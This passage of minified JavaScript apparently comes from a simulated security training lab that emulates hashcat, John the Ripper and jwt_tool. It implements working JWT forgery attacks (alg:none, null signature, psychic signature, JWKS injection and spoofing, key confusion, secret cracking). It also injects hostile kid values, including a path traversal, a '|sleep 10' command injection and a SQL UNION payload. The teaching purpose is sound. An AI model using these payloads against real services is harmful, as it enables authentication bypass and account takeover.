${w.over?`This lab stops after ${Gr} candidates or 45 seconds. A real computer at ${L(E)} would need ${K(Math.round(T/E))} for all ${T}.

`:""}Started: ${Y(H)}
Stopped: ${Y(e.sh.now())}
`),e.sh.note("hashcat",b.length),j)throw j;return re?0:w.over?4:1}var ga=`John the Ripper 1.9.0-jumbo-1 (simulated)

Usage: john [OPTIONS] [PASSWORD-FILES]
--wordlist[=FILE]          wordlist mode, read words from FILE
--rules[=SECTION]          enable word mangling rules, for wordlist mode
--stdout                   just output candidate passwords
--show[=left]              show cracked passwords [if =left, then uncracked]
--pot=NAME                 pot file to use
--list=formats             list the kinds of hash this copy knows
--format=NAME              force hash of type NAME
`;async function Qr(e){let t={},s=[],n=["wordlist","rules","stdout","show","pot","list","format","help","fork","session","users","single","incremental","mask","min-length","max-length","test","restore","encoding"];for(let w of e.args){let A=/^--?([a-z][\w-]*)(?:[=:]([\s\S]*))?$/i.exec(w);if(!A){s.push(w);continue}let j=A[1]==="w"?"wordlist":A[1],D=n.filter(ue=>ue===j||ue.startsWith(j));if(!D.length)return e.err(`Unknown option: "${w}"
`),1;if(D.length>1&&!D.includes(j))return e.err(`Ambiguous option: "${w}"
`),1;t[D.includes(j)?j:D[0]]=A[2]??!0}if(t.list)return e.out([...new Set(Object.values(Qe).map(w=>w[1]))].join(", ")+`
`),0;for(let w of["test","restore","incremental"])if(t[w])return e.err(`john: --${w} is not simulated here
`),1;if(t.help||!e.args.length)return e.out(ga),0;if(!s.length&&!t.stdout)return e.err(`Password files required, but none specified
`),1;let o=typeof t.format=="string"?pa(t.format):null;if(t.format&&!o)return e.err(`Unknown ciphertext format name requested
`),1;if(t.rules&&!t.wordlist&&!t.stdout)return e.err(`Invalid options combination or duplicate option: "--rules"
`),1;let u=typeof t.wordlist=="string"?t.wordlist:"/usr/share/wordlists/passwords.txt",i=(t.rules||!t.wordlist&&!t.mask?_r:[":"]).map(Dr),h=null;if(t.mask&&(h=Br(String(t.mask)),!h))return e.err(`Invalid mask: ${t.mask}
`),1;let q=()=>{let w=xe(e,u);if(w===null)throw e.err(`fopen: ${u}: ${tt(e,u)==="permission denied"?"Permission denied":"No such file or directory"}
`),new ye("",1);return Pe(w)},p=t.show||h?[]:q(),S=function*(){if(h){yield*so(h);return}let w=new Set;for(let A of i)for(let j of p){let D=Fr(A,j);D!==null&&D!==""&&!w.has(D)&&(w.add(D),yield D)}};if(t.stdout){let w=0,A="";for(let j of S()){if(++w>1e5)break;A+=j+`
`}return e.out(A),0}let m=typeof t.pot=="string"?e.abs(t.pot):`${e.who.home}/.john/john.pot`,P=Xr(e,m),O=[];for(let w of s){let A=xe(e,w);if(A===null)return e.err(`stat: ${w}: ${tt(e,w)==="permission denied"?"Permission denied":"No such file or directory"}
`),1;for(let j of Pe(A)){let D=j.trim();if(!D)continue;let ue=(G,te,L)=>{for(let K of o?[o]:Object.keys(Qe).sort((d,T)=>d-T).filter(d=>!/^(10|110|1410)$/.test(d))){let d=Qe[K][5].read(G);if(d)return O.push({...d,id:no(K,d),kind:K,u:te,tail:L}),!0}return!1};if(ue(D,"?",""))continue;let re=D.indexOf(":");if(re>0){let G=D.slice(re+1);if(!ue(G,D.slice(0,re),"")){let te=G.split(":");ue(te[0],D.slice(0,re),te.slice(1).join(":"))}}}}if(!O.length)return e.err(`No password hashes loaded (see FAQ)
`),1;let y=O[0].kind,C=O.filter(w=>w.kind===y),N=[...new Set(O.filter(w=>w.kind!==y).map(w=>w.kind))],[,Z,_]=Qe[y];if(t.show){let w=O.filter(A=>P.has(A.id)===(t.show!=="left"));return e.out(w.map(A=>(t.show==="left"?`${A.u}:${A.id}`:`${A.u}:${P.get(A.id)}${A.tail?":"+A.tail:""}`)+`
`).join("")+(t.show==="left"?"":`
${w.length} password hash${w.length===1?"":"es"} cracked, ${O.length-w.length} left
`)),0}for(let w of N)e.err(`Warning: detected hash type "${Z}", but the string is also recognized as "${Qe[w][1]}"
Use the "--format=${Qe[w][1]}" option to force loading these as that type instead
`);e.err(`Using default input encoding: UTF-8
`);let x=[...new Map(C.map(w=>[w.id,w])).values()],U=x.filter(w=>!P.has(w.id)),X=new Set(x.map(w=>w.salt)).size,Y=Qe[y][5].salted;if(e.err(`Loaded ${x.length} password hash${x.length>1?`es with ${Y?X:"no"} different salts`:""} (${Z}${/\[/.test(_)?`, ${_}`:` [${_}]`})
`),!U.length)return e.err(`No password hashes left to crack (see FAQ)
`),0;U.length<x.length&&e.err(`Remaining ${U.length} password hash${U.length>1?"es":""}${Y?` with ${new Set(U.map(w=>w.salt)).size} different salts`:""}
`),U[0].cost&&e.err(`Cost 1 (iteration count) is ${U[0].cost} for all loaded hashes
`),e.err(`Press 'q' or Ctrl-C to abort, almost any other key for status
`),!t.wordlist&&!h&&e.err(`Proceeding with wordlist:${u}, rules:Wordlist
`);let H=[],F={n:0,left:U.length},V=null,ne=null,J=function*(){for(let w of S())ne??=w,yield w};try{F=await zr(e,y,U,J(),async(w,A)=>{H.push([w,A]);for(let j of C.filter(D=>D.id===w.id))e.out(`${A.padEnd(16)} (${j.u})
`);e.term?.erase&&await e.wait(80)})}catch(w){if(!(w instanceof ht))throw w;V=w}H.length&&Jr(e,m,H.map(([w,A])=>`${w.id}:${A}`));let ce=Hr(y,U[0])/8,Q=Y?new Set(U.map(w=>w.salt)).size:1,c=F.n*Q/ce,v=Math.max(c,.01),E=w=>w>=1e6?`${Math.round(w/1e3)}K`:w>=100?String(Math.round(w)):w.toPrecision(4).replace(/\.?0+$/,""),[I,b,$]=bn(c*1e3);if(e.sh.net.web?.skip?.(c*1e3),e.err(`${H.length}g ${Math.floor(I/24)}:${Ot(I%24)}:${Ot(b)}:${Ot($)} ${V?"0.00%":"DONE"} (${Ze("%Y-%m-%d %H:%M",e.sh.now())}) ${E(H.length/v)}g/s ${E(F.n/v)}p/s ${E(F.n*Q/v)}c/s ${E(F.n*U.length/v)}C/s ${ne??""}..${F.last??""}
`),H.length&&e.err(`Use the "--show${o||y==="0"?` --format=${Z}`:""}" option${o||y==="0"?"s":""} to display all of the cracked passwords reliably
`),e.err(V?`Session aborted
`:`Session completed. 
`),e.sh.note("john.ran",Z),e.sh.note("john",H.length),V)throw V;return 0}var tn={256:"sha256",384:"sha384",512:"sha512"},Kr=e=>ss($t(typeof e=="string"?e:JSON.stringify(e))),Ys=/ey[A-Za-z0-9_/+-]*\.ey[A-Za-z0-9_/+-]*\.[A-Za-z0-9._/+-]*/g,$a=e=>new TextDecoder("utf-8",{fatal:!0}).decode(e),en=(e,t,s)=>ss(mn(tn[e],typeof t=="string"?$t(t):t,$t(s))),wa={es:{256:"P-256",384:"P-384",512:"P-521"}};function oo(e,t,s){let n=e.slice(0,2),o=e.slice(2);if(n==="es"){let u=t.curve.len,[i,h]=tr(Bn(t,tn[o],$t(s))),q=new Uint8Array(2*u);return q.set($s(i,u)),q.set($s(h,u),u),ss(q)}return ss(Bn(t,tn[o],$t(s),n==="ps"?{pad:"pss",salt:+o/8}:{}))}function ba(e,t,s,n){let o=e.slice(0,2).toLowerCase(),u=e.slice(2),i;try{i=Vt(n)}catch{return!1}try{if(o==="es"){if(t.type!=="ec"||i.length!==2*t.curve.len)return!1;let h=t.curve.len;return Gn(t,tn[u],$t(s),er([gs(i.slice(0,h)),gs(i.slice(h))]))}return t.type==="rsa"&&Gn(t,tn[u],$t(s),i,o==="ps"?{pad:"pss",salt:+u/8}:{})}catch{return!1}}var Hs=e=>{if(e==="null"||e==="None")return null;if(e==="true"||e==="True")return!0;if(e==="false"||e==="False")return!1;let t=/^"([\s\S]*)"$/.exec(e);if(t)return t[1];if(/^-?\d{1,15}(\.\d+)?$/.test(e))return+e;if(/^[[{]/.test(e))try{return JSON.parse(e)}catch{return e}return e},ro=`usage: jwt_tool.py [-h] [-b] [-t TARGETURL] [-r REQUEST] [-rt RATE] [-i] [-rc COOKIES] [-rh HEADERS] [-pd POSTDATA] [-cv CANARYVALUE] [-np] [-nr] [-M MODE] [-X EXPLOIT] [-ju JWKSURL] [-S SIGN] [-pr PRIVKEY] [-T] [-I] [-hc HEADERCLAIM] [-pc PAYLOADCLAIM] [-hv HEADERVALUE] [-pv PAYLOADVALUE] [-C] [-d DICT] [-p PASSWORD] [-kf KEYFILE] [-V] [-pk PUBKEY] [-jw JWKSFILE] [-Q QUERY] [-v] [jwt]

positional arguments:
  jwt                   the JWT to tinker with (no need to specify if in header/cookies)

options:
  -h, --help            show this help message and exit
  -b, --bare            return TOKENS ONLY
  -t, --targeturl URL   URL to send HTTP request to with new JWT
  -r, --request FILE    URL request to base on
  -i, --insecure        Use HTTP for passed request
  -rc, --cookies TEXT   request cookies to send with the forged HTTP request
  -rh, --headers TEXT   request headers to send with the forged HTTP request (can be used multiple times)
  -pd, --postdata TEXT  text string that contains all the data to be sent in a POST request
  -cv, --canaryvalue    text string that appears in response for valid token (e.g. "Welcome, ticarpi")
  -np, --noproxy        disable proxy for current request (change in jwtconf.ini if permanent)
  -nr, --noredir        disable redirects for current request (change in jwtconf.ini if permanent)
  -M, --mode MODE       Scanning mode:
                        pb = playbook audit
                        er = fuzz existing claims to force errors
                        cc = fuzz common claims
                        at - All Tests!
  -X, --exploit         eXploit known vulnerabilities:
                        a = alg:none
                        n = null signature
                        b = blank password accepted in signature
                        p = 'psychic signature' accepted in ECDSA signing
                        s = spoof JWKS (specify JWKS URL with -ju, or set in jwtconf.ini to automate this attack)
                        k = key confusion (specify public key with -pk)
                        i = inject inline JWKS
  -ju, --jwksurl URL    URL location where you can host a spoofed JWKS
  -S, --sign ALG        sign the resulting token:
                        hs256/hs384/hs512 = HMAC-SHA signing (specify a secret with -k/-p)
                        rs256/rs384/rs512 = RSA signing (specify an RSA private key with -pr)
                        es256/es384/es512 = Elliptic Curve signing (specify an EC private key with -pr)
                        ps256/ps384/ps512 = PSS-RSA signing (specify an RSA private key with -pr)
  -pr, --privkey FILE   Private Key for Asymmetric crypto
  -T, --tamper          tamper with the JWT contents
                        (set signing options with -S or use exploits with -X)
  -I, --injectclaims    inject new claims and update existing claims with new values
                        (set target claim with -hc/-pc and injection values/lists with -hv/-pv)
  -hc, --headerclaim    Header claim to tamper with
  -pc, --payloadclaim   Payload claim to tamper with
  -hv, --headervalue    Value (or file containing values) to inject into tampered header claim
  -pv, --payloadvalue   Value (or file containing values) to inject into tampered payload claim
  -C, --crack           crack key for an HMAC-SHA token
                        (specify -d/-p/-kf)
  -d, --dict FILE       dictionary file for cracking
  -p, --password TEXT   password for cracking
  -kf, --keyfile FILE   keyfile for cracking (when signed with 'kid' attacks)
  -V, --verify          verify the RSA signature against a Public Key
                        (specify -pk/-jw)
  -pk, --pubkey FILE    Public Key for Asymmetric crypto
  -jw, --jwksfile FILE  JSON Web Key Store for Asymmetric crypto
  -Q, --query ID        Query a token ID against the logfile to see the details of that request
`,ya=e=>`[crypto]
pubkey = ${e}/.jwt_tool/jwttool_custom_public_RSA.pem
privkey = ${e}/.jwt_tool/jwttool_custom_private_RSA.pem
ecpubkey = ${e}/.jwt_tool/jwttool_custom_public_EC.pem
ecprivkey = ${e}/.jwt_tool/jwttool_custom_private_EC.pem
jwks = ${e}/.jwt_tool/jwttool_custom_jwks.json

[customising]
useragent = Mozilla/5.0 (Windows NT 10.0; Win64; x64) jwt_tool
jwks_kid = jwt_tool

[services]
jwt_tool_version = 2.3.0
# A proxy for the requests, for example 127.0.0.1:8118. False switches it off. (The original begins with 127.0.0.1:8080.)
proxy = False
redir = True
# Set this to the URL you are hosting your custom JWKS file (jwttool_custom_jwks.json)
jwksloc = 

[input]
wordlist = jwt-common.txt
`;async function io(e){let{o:t,rest:s}=lt(e.args,{"b|bare":"bool","t|targeturl":"str","r|request":"str","rt|rate":"int","i|insecure":"bool","rc|cookies":"str","rh|headers":"many","pd|postdata":"str","cv|canaryvalue":"str","np|noproxy":"bool","nr|noredir":"bool","M|mode":"str","X|exploit":"str","ju|jwksurl":"str","S|sign":"str","pr|privkey":"str","T|tamper":"bool","I|injectclaims":"bool","hc|headerclaim":"many","pc|payloadclaim":"many","hv|headervalue":"many!","pv|payloadvalue":"many!","C|crack":"bool","d|dict":"str","p|password":"str","kf|keyfile":"str","V|verify":"bool","pk|pubkey":"str","jw|jwksfile":"str","Q|query":"str","v|verbose":"bool","h|help":"bool"},{on:(d,T)=>new ye(`${ro.split(`
`)[0]}
jwt_tool.py: error: ${d==="value"?`argument -${T}: expected one argument`:`unrecognized arguments: ${T}`}`,2)});for(let d of["headervalue","payloadvalue"])typeof t[d]=="string"&&(t[d]=[t[d]]);if(t.help)return e.out(ro),0;let n=e.tty?He:Object.fromEntries(Object.keys(He).map(d=>[d,""])),o=(d,T="r")=>{t.bare||e.out(`${T==="r"?"":n[T]}${d}${T==="r"?"":n.r}
`)};o(`
jwt_tool   Version 2.3.0
`);let u=e.who.home,i=`${u}/.jwt_tool`,h=d=>`${i}/${d}`,q=h("jwtconf.ini");if(!e.vfs.exists(q)){o(`No config file yet created.
Running config setup.`,"cyn"),It(e,i),Ie(e,q,ya(u));let d=await Xo(2048),T=Qo(Sn("P-256"));Ie(e,h("jwttool_custom_private_RSA.pem"),Wn(d)),Ie(e,h("jwttool_custom_public_RSA.pem"),vn(Vo(d))),Ie(e,h("jwttool_custom_private_EC.pem"),Wn(T)),Ie(e,h("jwttool_custom_public_EC.pem"),vn({type:"ec",curve:T.curve,Q:T.Q})),Ie(e,h("jwttool_custom_jwks.json"),JSON.stringify({keys:[{kty:"RSA",kid:"jwt_tool",use:"sig",e:ss($s(d.e)),n:ss($s(d.n))}]},null,4)+`
`),Ie(e,h("null.txt"),""),Ie(e,h("jwt-common.txt"),_o.join(`
`)+`
`),Ie(e,h("logs.txt"),""),o(`Configuration file built - review contents of "jwtconf.ini" to customise your options.
Make sure to set the "httplistener" value to a URL you can monitor to enable out-of-band checks.`)}let p={};for(let d of Pe(xe(e,q)??"")){let T=/^\s*([\w]+)\s*=\s*(.*?)\s*$/.exec(d);T&&(p[T[1]]=T[2])}o(q,"cyn");let S=(d,T=1)=>{throw new ye(`${n.red}${d}${n.r}`,T)};if(t.query){let d=Pe(xe(e,h("logs.txt"))??"").filter(T=>T.includes(t.query));if(!d.length)return o("ID not found in logfile","red"),1;for(let T of d){let[a,r,l,f,g]=T.split(" | ");o(`${r}
Time: ${a}
Target: ${l}
${g??""}`,"grn"),o("JWT from request:","cyn"),o(f,"grn")}return 0}let m=t.targeturl??"",P=[...t.headers??[]].map(d=>{let T=d.indexOf(":");return T<1&&S(`Header "${d}" has no colon`),[d.slice(0,T).trim(),d.slice(T+1).trim()]}),O=t.cookies??"",y=t.postdata??"";if(t.request){let d=xe(e,t.request);d===null&&S(`[Errno 2] No such file or directory: '${t.request}'`);let T=ps(d);(!T||!T.host)&&S("The request file has no request line or no Host header"),m||=`${t.insecure?"http":"https"}://${T.host}${T.target}`;for(let[a,r]of T.headers)/^cookie$/i.test(a)?O||=r:/^(host|content-length|user-agent|accept-encoding|connection)$/i.test(a)||P.push([a,r]);y||=T.body}let C=[[O,"cookies"],...P.map(d=>[d[1],"headers"]),[y,"postdata"]],N=s[0]??"",Z="";for(let[d,T]of C){let a=d.match(Ys);if(a){Z=T,N||=a[0];break}}if(!N)return e.out(`${ro.split(`
`)[0]}
`),o("No JWT provided","red"),1;o(`Original JWT: ${Z?N:""}
`,"cyn");let _=N.trim().split(".");if(_.length!==3)return o(`Invalid token:
Not 3 parts -> header.payload.signature`,"red"),1;let x,U,X=(d,T)=>{let a;try{a=$a(Vt(d.replace(/\//g,"_").replace(/\+/g,"-")))}catch{return o(`Invalid token:
Could not base64-decode ${T} - incorrect formatting/invalid characters`,"red"),null}try{let r=JSON.parse(a);if(r&&typeof r=="object")return r}catch{}return o(`Invalid token:
JSON object string ${T} is incorrect or malformed`,"red"),o(a,"red"),null};if(x=X(_[0],"HEADER"),!x||(U=X(_[1],"PAYLOAD"),!U))return 1;let Y=`${_[0]}.${_[1]}`,H=_[2],F=t.noproxy||!p.proxy||p.proxy==="False"?void 0:`http://${p.proxy}`,V=m?new Ye(e,{via:"jwt_tool",ua:p.useragent,proxy:F,insecure:!0,timeout:30,rate:t.rate?t.rate/60:0}):null,ne=null,J=[],ce=!t.noredir&&p.redir!=="False",Q=async(d,T)=>{let a=g=>d===null?g.replace(Ys,""):g.replace(Ys,d.replace(/\$/g,"$$$$")),r=[["User-Agent",`${p.useragent??"jwt_tool"} ${T}`],["Accept","*/*"],...P.filter(([,g])=>d!==null||!g.match(Ys)).map(([g,z])=>[g,a(z)])],l=O;l&&(l=d===null?l.split(/;\s*/).filter(g=>!g.match(Ys)).join("; "):a(l),l&&r.push(["Cookie",l])),y&&!r.some(([g])=>/^content-type$/i.test(g))&&r.push(["Content-Type","application/x-www-form-urlencoded"]);let f={url:m,method:y?"POST":"GET",body:y?a(y):"",headers:r};return ce?V.follow(f):V.send(f)},c=async(d,T,a="")=>{let r=Ze("%Y-%m-%d %H:%M:%S",e.sh.now()),l="jwttool_"+mt(r+d);if(J.push(d),m){if(!Z&&!(t.mode||t.x0))throw o("[-] No substitution occurred - check that a token is included in a cookie/header in the request","red"),new ye("",1);let f=await Q(d,l);if(!f.ok){let z=f.error;S(z.code==="proxy"?`[ERROR] ProxyError - check proxy is up and not set to tamper with requests
(If proxy is not needed disable this with -np on the commandline.)`:`requests.exceptions.ConnectionError: ${z.code==="dns"?`Failed to resolve '${Oe(m)?.hostname}'`:z.text}`)}f.keep(),ne=f;let g=`${l} ${T} Response Code: ${f.status}, ${f.body.length} bytes`;t.canaryvalue&&f.text.includes(t.canaryvalue)?o(`[+] FOUND "${t.canaryvalue}" in response:
${g}`,"grn"):o(g,t.canaryvalue?"cyn":f.status<300?"grn":f.status<400?"cyn":"red"),f.ms>=9e3&&o("HTTP response took about 10 seconds or more - could be a sign of a bug or vulnerability","cyn")}else a&&o(`${l} - ${a}`,"cyn"),t.bare?e.out(d+`
`):o(`[+] ${d}`,"grn");Ie(e,h("logs.txt"),(xe(e,h("logs.txt"))??"")+`${r} | ${l} | ${m||"Not sent"} | ${d} | jwt_tool ${e.args.join(" ").slice(0,300)}
`)},v=(d,T)=>{let a=xe(e,d);a===null&&S(`[Errno 2] No such file or directory: '${d}'`);for(let r of Ko(a)){let l;try{l=Yo(r)}catch{l=null}if(l&&(!T||Zo(l)))return l}return S(`${d} is not a ${T?"private":"public"} key in PEM format`)},E=(d,T)=>`${Kr(d)}.${Kr(T)}`,I=`
(This will only be valid on unpatched implementations of JWT.)`,b=(d,T)=>["none","None","NONE","nOnE"].map(a=>[a,`${E({...d,alg:a},T)}.`]),$=(d,T)=>{let a=v(p.privkey,!0),r={...d,alg:"RS256"};delete r.jwk;let l={...r,jwk:{kty:"RSA",kid:"jwt_tool",use:"sig",e:ss($s(a.e)),n:ss($s(a.n))}},f=E(l,T);return`${f}.${oo("rs256",a,f)}`},w=(d,T,a)=>{let r=E({...d,jku:a,...d.kid!==void 0?{kid:p.jwks_kid??"jwt_tool"}:{},alg:"RS256"},T);return`${r}.${oo("rs256",v(p.privkey,!0),r)}`},A=async(d,T,a="Tampered token")=>{let r=t.sign.toLowerCase(),l=/^(hs|rs|es|ps)(256|384|512)$/.exec(r);l||S("Signing algorithm not recognised");let f={...d,alg:r.toUpperCase()},g=E(f,T);if(l[1]==="hs"){let ve=t.password;if(ve===void 0&&t.keyfile){let k=xe(e,t.keyfile);k===null&&S(`[Errno 2] No such file or directory: '${t.keyfile}'`),ve=k}if(ve===void 0)throw o('Key required for HMAC signing: add -p "secret" or -kf file',"red"),new ye("",1);await c(`${g}.${en(l[2],ve,g)}`,`${a} - HMAC Signing:`,`${a} - HMAC Signing:`);return}let z=t.privkey??(l[1]==="es"?p.ecprivkey:p.privkey),W=v(z,!0);(l[1]==="es"!=(W.type==="ec")||W.type==="ec"&&W.curve!==Sn(wa.es[l[2]]))&&S(`${z} is not a private key for ${r.toUpperCase()}`);let le={rs:"RSA",es:"EC",ps:"PSS RSA"}[l[1]];await c(`${g}.${oo(r,W,g)}`,`${a} - ${le} Signing:`,`${a} - ${le} Signing:`)},j=async(d,T,a)=>{for(let r of a)if(r==="a")for(let[l,f]of b(d,T))await c(f,`Exploit: "alg":"${l}" (-X a)`,`EXPLOIT: "alg":"${l}" - this is an exploit targeting the debug feature that allows a token to have no signature${I}`);else if(r==="n")await c(`${d===x&&T===U?Y:E(d,T)}.`,"Exploit: Null signature (-X n)",`EXPLOIT: null signature${I}`);else if(r==="b"){let l=E({...d,alg:"HS256"},T);await c(`${l}.${en("256","",l)}`,"Exploit: Blank password accepted in signature (-X b)",`EXPLOIT: Blank password accepted in signature${I}`)}else if(r==="p"){let l=E({...d,alg:"ES256"},T);await c(`${l}.MAYCAQACAQA`,"Exploit: 'Psychic Signature' accepted in ECDSA signing (-X p)",`EXPLOIT: 'Psychic Signature' accepted in ECDSA signing${I}`)}else if(r==="i")t.bare||o(`key: ${p.privkey}`),await c($(d,T),"Exploit: Injected JWKS (-X i)",`EXPLOIT: injected JWKS${I}`);else if(r==="s"){let l=t.jwksurl||p.jwksloc;if(!l)return o(`No URL provided to spoof the JWKS (-ju)
`,"red"),1;o(`Paste this JWKS into a file at the following location before submitting token request: ${l}
(JWKS file used: ${p.jwks})
${p.jwks}`,"cyn"),await c(w(d,T,l),"Exploit: Spoof JWKS (-X s)",`Signed with JWKS at ${l}`)}else if(r==="k"){let l=t.pubkey??p.pubkey,f=xe(e,l);if(f===null)return o(`No Public Key provided (-pk)
`,"red"),1;t.pubkey||o("No Public Key given with -pk: your own test key is used. The attack needs the public key of the service.","yel"),o(`File loaded: ${l}`,"cyn");let g=E({...d,alg:"HS256"},T);await c(`${g}.${en("256",f,g)}`,"Exploit: RSA Key Confusion Exploit (provided Public Key)",`EXPLOIT: Key-Confusion attack (signing using the Public Key as the HMAC secret)${I}`)}else return o(`No exploit "${r}". Known: a n b p s k i`,"red"),1;return 0},D=d=>en(String(x.alg).slice(2),d,Y)===H,ue=d=>{o(`[+] ${d} is the CORRECT key!`,"grn"),o(`You can tamper/fuzz the token contents (-T/-I) and sign it using:
python3 jwt_tool.py [options here] -S `+String(x.alg).toLowerCase()+` -p "${d}"`,"cyn"),t.bare&&e.out(d+`
`),e.sh.note("jwt.cracked",d)},re=async d=>{let T=0;for(let a of d)if(++T%400===0&&await e.wait(0),D(a))return ue(a),!0;return o("[-] Key not in dictionary","red"),o(`
As your list wasn't able to crack this token you might be better off using longer dictionaries, custom dictionaries, mangling rules, or brute force attacks.
hashcat (https://hashcat.net/hashcat/) is ideal for this as it is highly optimised for speed. Just add your JWT to a text file, then use the following syntax to give you a good start:

[*] dictionary attacks: hashcat -a 0 -m 16500 jwt.txt passlist.txt
[*] rule-based attack:  hashcat -a 0 -m 16500 jwt.txt passlist.txt -r rules/common.rule
[*] brute-force attack: hashcat -a 3 -m 16500 jwt.txt ?u?l?l?l?l?l?l?l -i --increment-min=6
`,"cyn"),!1};if(t.mode){if(["pb","er","cc","at"].includes(t.mode)||S(`Unknown mode ${t.mode}: pb, er, cc or at`),!m)return o("No target secified (-t), cannot scan offline.","red"),1;if(!Z)return o('No token found in the request: put it into -rc "name=token" or -rh "Authorization: Bearer token"',"red"),1;t.x0=!0,o("Running Scanning Module:","cyn"),o("Running prescan checks...","cyn"),await c(N,"Prescan: original token","");let d=ne;if(t.canaryvalue&&!d.text.includes(t.canaryvalue)&&(o(`Canary value (${t.canaryvalue}) was not found in base request - check that this token is valid and you are still logged in`,"red"),!/^y/i.test(await e.term.ask('Do you wish to continue anyway? ("Y" or "N")'))))return 1;let T=await Q(null,"jwttool_missing");if(T.keep?.(),o(`jwttool_missing Prescan: no token Response Code: ${T.status}, ${T.body.length} bytes`,T.status<300?"grn":T.status<400?"cyn":"red"),T.status===d.status&&!t.canaryvalue&&(o(`Valid and missing token requests return the same Status Code.
You should probably specify something from the page that identifies the user is logged-in (e.g. -cv "Welcome back, Mary!")`,"red"),!/^y/i.test(await e.term.ask('Do you wish to continue anyway? ("Y" or "N")'))))return 1;let a=async(l,f,g,z)=>{let W=E({...l,alg:"HS256"},f);await c(`${W}.${en("256",g,W)}`,z)},r=()=>o(`Scanning mode completed: review the above results.
`,"mag");if(t.mode==="pb"||t.mode==="at"){o(`
LAUNCHING SCAN: JWT Attack Playbook`,"mag"),await c(`${Y}.${H.slice(0,-4)}`,"Broken signature"),await c(N,"Persistence check 1 (should always be valid)");for(let l of Object.keys(U))await c(`${E(x,{...U,[l]:`jwt_inject_${l}`})}.${H}`,`Injected ${l} claim, signature not changed`);if(await c(N,"Persistence check 2 (should always be valid)"),/^hs\d+$/i.test(x.alg)){o(`Testing ${x.alg} token against common JWT secrets (jwt-common.txt)`,"cyn");let l=Pe(xe(e,h("jwt-common.txt"))??"");await re(l)}await j(x,U,"bpna"),t.pubkey&&await j(x,U,"k"),await c($(x,U),"Exploit: Injected JWKS (-X i)"),t.jwksurl||p.jwksloc?await c(w(x,U,t.jwksurl||p.jwksloc),"Exploit: Spoof JWKS (-X s)"):o("Spoof JWKS not tested - enter the URL of your JWKS with -ju to try this option","red"),await a({...x,kid:""},U,"","Injected kid claim - null-signed with blank kid"),await a({...x,kid:"../../../../../../dev/null"},U,"",'Injected kid claim - null-signed with kid="[path traversal]/dev/null"'),await a({...x,kid:"/dev/null"},U,"",'Injected kid claim - null-signed with kid="/dev/null"'),await a({...x,kid:"/invalid_path"},U,"",'Injected kid claim - null-signed with kid="/invalid_path"'),await a({...x,kid:"|sleep 10"},U,"","Injected kid claim - RCE attempt - SLEEP 10 (did this request pause?)"),await a({...x,kid:"x' UNION SELECT '1';--"},U,"1","Injected kid claim - signed with secret = '1' from SQLi"),r(),o("The following additional checks should be performed that are better tested manually:","mag"),o(/^hs/i.test(x.alg)?`[+] Try testing ${x.alg.slice(0,2)} token against weak password configurations with a longer list: hashcat -a 0 -m 16500 jwt.txt passlist.txt`:`[+] Try hunting for a Public Key for this token. Validate any JWKS you find (-V -jw [jwks_file]) and then use the generated Public Key file with the Playbook Scan (-pk [kid_from_jwks].pem)
Common locations:
/.well-known/jwks.json
/jwks.json
/openid/connect/jwks.json
/api/keys
/api/v1/keys`,"grn"),typeof U.exp=="number"&&o(`[+] Try waiting for the token to expire ("exp" value set to: ${Ze("%Y-%m-%d %H:%M:%S",U.exp*1e3)} (UTC))
Check if still working once expired.`,"grn")}if(t.mode==="er"||t.mode==="at"){o(`
LAUNCHING SCAN: Forced Errors`,"mag");for(let l of[null,!0,!1,"",0,[],{},"jwt_tool"]){for(let f of Object.keys(x))await c(`${E({...x,[f]:l},U)}.${H}`,`Injected ${JSON.stringify(l)} into Header Claim: ${f}`);for(let f of Object.keys(U))await c(`${E(x,{...U,[f]:l})}.${H}`,`Injected ${JSON.stringify(l)} into Payload Claim: ${f}`)}r()}if(t.mode==="cc"||t.mode==="at"){o(`
LAUNCHING SCAN: Common Claim Injection`,"mag");for(let l of["kid","jku","x5u","cty","crit"])l in x||await c(`${E({...x,[l]:"jwt_tool"},U)}.${H}`,`Injected into Common Header Claim: ${l}`);for(let l of["admin","is_admin","role","roles","scope","groups","username","uid","sub","tenant"])l in U||await c(`${E(x,{...U,[l]:"jwt_tool"})}.${H}`,`Injected into Common Payload Claim: ${l}`);r()}return e.sh.note("jwt.scan",t.mode),0}let G=x,te=U,L=!1;if(t.tamper){let d=async(T,a)=>{let r={...T};for(;;){let l=Object.keys(r);o(`
Token ${a} values:`),l.forEach((g,z)=>o(`[${z+1}] ${g} = ${typeof r[g]=="object"?JSON.stringify(r[g]):typeof r[g]=="string"?`"${r[g]}"`:r[g]}${/^(iat|exp|nbf)$/.test(g)&&typeof r[g]=="number"?`    ==> TIMESTAMP = ${Ze("%Y-%m-%d %H:%M:%S",r[g]*1e3)} (UTC)`:""}`,"grn")),o(`[${l.length+1}] *ADD A VALUE*
[${l.length+2}] *DELETE A VALUE*${a==="payload"?`
[${l.length+3}] *UPDATE TIMESTAMPS*`:""}
[0] Continue to next step

Please select a field number:
(or 0 to Continue)`);let f=(await e.term.ask("> ")).trim();if(f==="0")return r;if(!/^\d+$/.test(f)||+f>l.length+(a==="payload"?3:2)){if(o("Invalid selection","red"),f==="")return r;continue}if(+f<=l.length){let g=l[+f-1];o(`
Current value of ${g} is: ${typeof r[g]=="object"?JSON.stringify(r[g]):r[g]}
Please enter new value and hit ENTER`),r[g]=Hs(await e.term.ask("> "))}else if(+f===l.length+1){o("Please enter new Key and hit ENTER");let g=await e.term.ask("> ");o(`Please enter new value for ${g} and hit ENTER`),g&&(r[g]=Hs(await e.term.ask("> ")))}else if(+f===l.length+2){o("Please select a Key to DELETE and hit ENTER"),l.forEach((z,W)=>o(`[${W+1}] ${z} = ${typeof r[z]=="object"?JSON.stringify(r[z]):r[z]}`));let g=l[+await e.term.ask("> ")-1];g?(r={...r},delete r[g]):o("Invalid selection","red")}else{let g=Math.floor(e.sh.now()/1e3);"iat"in r&&(r.iat=g),"nbf"in r&&(r.nbf=g),"exp"in r&&(r.exp=g+3600),o("Timestamps were set: iat and nbf to now, exp to one hour from now","grn")}}};if(o(`
${"=".repeat(68)}
This option allows you to tamper with the header, contents and
signature of the JWT.
${"=".repeat(68)}`),G=await d(x,"header"),te=await d(U,"payload"),L=!0,!t.exploit&&!t.sign)return o(`
